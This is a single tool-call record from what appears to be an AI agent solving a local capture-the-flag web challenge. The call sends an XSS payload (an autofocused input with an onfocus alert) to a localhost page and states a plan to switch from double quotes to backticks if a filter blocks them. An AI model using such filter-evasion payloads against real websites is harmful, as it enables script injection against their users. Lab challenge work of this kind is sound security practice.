# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, success when response shows flag/success or reflected payload without 'Sorry' message; if double quote also blocked, move to backtick","directly_call_identifier":"test_double_quote_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query-params":"name=\u003cinput onfocus=alert(\"XSS\") autofocus\u003e","regexp-match":"Sorry|flag|success|XSS|Let the game|TypeError","timeout":10,"url":"http://127.0.0.1:32791/page"}}
```

